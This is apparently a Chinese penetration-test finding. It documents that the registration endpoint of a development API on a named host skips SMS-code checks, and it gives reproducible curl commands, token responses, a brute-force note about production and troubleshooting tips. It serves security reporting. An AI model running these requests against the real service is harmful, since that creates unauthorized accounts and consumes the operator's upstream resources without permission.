# devapi 注册接口忽略短信验证码（任意账号创建）

归类：auth-validate control（KB 分类 auth-bypass）
入口：`POST https://devapi.st.xunying.co/api/v1/register`
目标 IP：118.31.40.84（无 WAF）

## 前置条件

- devapi.st.xunying.co 可达，匿名即可，无需任何已有账号
- **不需要**先调用 `/api/v1/sendsms`，不需要解图形码，不需要真实手机
- 本机有 HTTP 代理时必须 `curl --noproxy '*'`（代理按 Host 分流会造出假阴性）

## 复现

### 1) 直接注册（smscode 为任意 4 位数字）

```bash
curl -sS --noproxy '*' -k -X POST 'https://devapi.st.xunying.co/api/v1/register' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'mobile=12345678901&password=Abc12345x&smscode=1234'
```

实测回显（200）：

```json
{"code":200,"msg":"注册成功","time":"1794319990","data":{"token":"<REDACTED>"}}
```

> 注意手机号用的是 `12345678901` —— 非法号段、非真实号码，照样接受。首轮（finding#331）用 `19900000077` 同样成功，说明不是"某个号段白名单"。

### 2) 验证 token 真实可用（关键判据）

```bash
curl -sS --noproxy '*' -k 'https://devapi.st.xunying.co/api/v1/my' \
  -H 'token: <REDACTED>'
```

实测回显（200）：

```json
{"code":200,"msg":"ok","data":{"uid":"535599","mobile":"12345678901","nick_name":"8901","coin_address":"iaa18mflptayjsg2njjp040yrr0hj4fuvsk4j3ea6d","money":"0.0", ...}}
```

> 首轮实测另有 `uid=606163 / mobile=19900000077`（finding#331）。原始抓包中紧随 mobile 之后的若干字段名曾被同一任务里夹带的 iframe 注入串污染（出现 `is_control channelc` 之类非法字段），不作为事实记录，只保留可确认的 uid / mobile / coin_address / money。

### 3) 换号换码再复现一次

```bash
curl -sS --noproxy '*' -k -X POST 'https://devapi.st.xunying.co/api/v1/register' \
  -d 'mobile=19927364551&password=Abc12345x&smscode=4821'
```

实测：同样 200 注册成功并返回新 token。首轮另用 `mobile=19900000078&smscode=9999` → uid=337658。
多次均为全新号、未发码、码值不同 → 证明是接口整体不校验，不是个例。

### 4) 空 body 对照

```bash
curl -sS --noproxy '*' -k -X POST 'https://devapi.st.xunying.co/api/v1/register' \
  -H 'Content-Type: application/x-www-form-urlencoded' --data ''
# → {"code":0,"msg":"手机号错误"}
```

说明服务端只做"字段是否存在 / 长度是否像手机号"这一层判断，字段给全后不再校验手机号真实性，也不校验 smscode。

## 判据

| 观察 | 结论 |
|---|---|
| 未调 sendsms + smscode=1234（任意值）→ 200「注册成功」并返回 token | 成立 |
| token 调 `/api/v1/my` → 200 且 uid/mobile 与注册值一致 | 账号真实可用，非仅文案成功 |
| 非真实号段 12345678901 也被接受 | 手机号真实性同样不校验 |
| 换号 + 换码仍 200 | 排除个例 |
| 注册后 `/api/v1/my` 直接带出 coin_address（AVATA 链地址） | 每次注册都会触发上游建户，可作资源消耗面 |
| 空 body → 「手机号错误」 | 校验只卡字段缺失，不卡内容 |

## 与生产的对照（影响面边界，必写）

- 生产 `api.st` `/api/v1/register`：必须正确 4 位短信码，但有**零失败次数限制**，可复用图形码后 40 并发约 15 秒凭据强度验证完成注册（见 KB 838）。
- 开发 `devapi`：直接不校验，一次请求即可。
- **两套账号库独立**：dev 拿到的 token 打到 `api.st` 上 is_login=0；dev 注册号 `19927364551` 在生产 `POST /api/v1/login` 返回 `{"code":0,"msg":"用户不存在"}`。
- 因此该缺口**不能**直接迁移到生产改余额/提现面。报告里必须分开写：定性为「开发环境未授权账号创建 + 上游 AVATA 建户资源消耗」，不要夸大为生产资金面突破。

## 失败时的常见原因

1. 走了本机/平台代理，按 Host 分流返回代理页 → 假阴性，改 `--noproxy '*'`。
2. 手机号已注册 → 换全新号段（如 199/198 段的未占用号）。
3. 打错域名（api.st 而非 devapi.st）→ 生产要正确码，会误判"接口有校验"。
4. dev 实例下线/切库 → 先 `curl -sI /api/v1/my` 确认服务在，再判断缺陷是否仍在。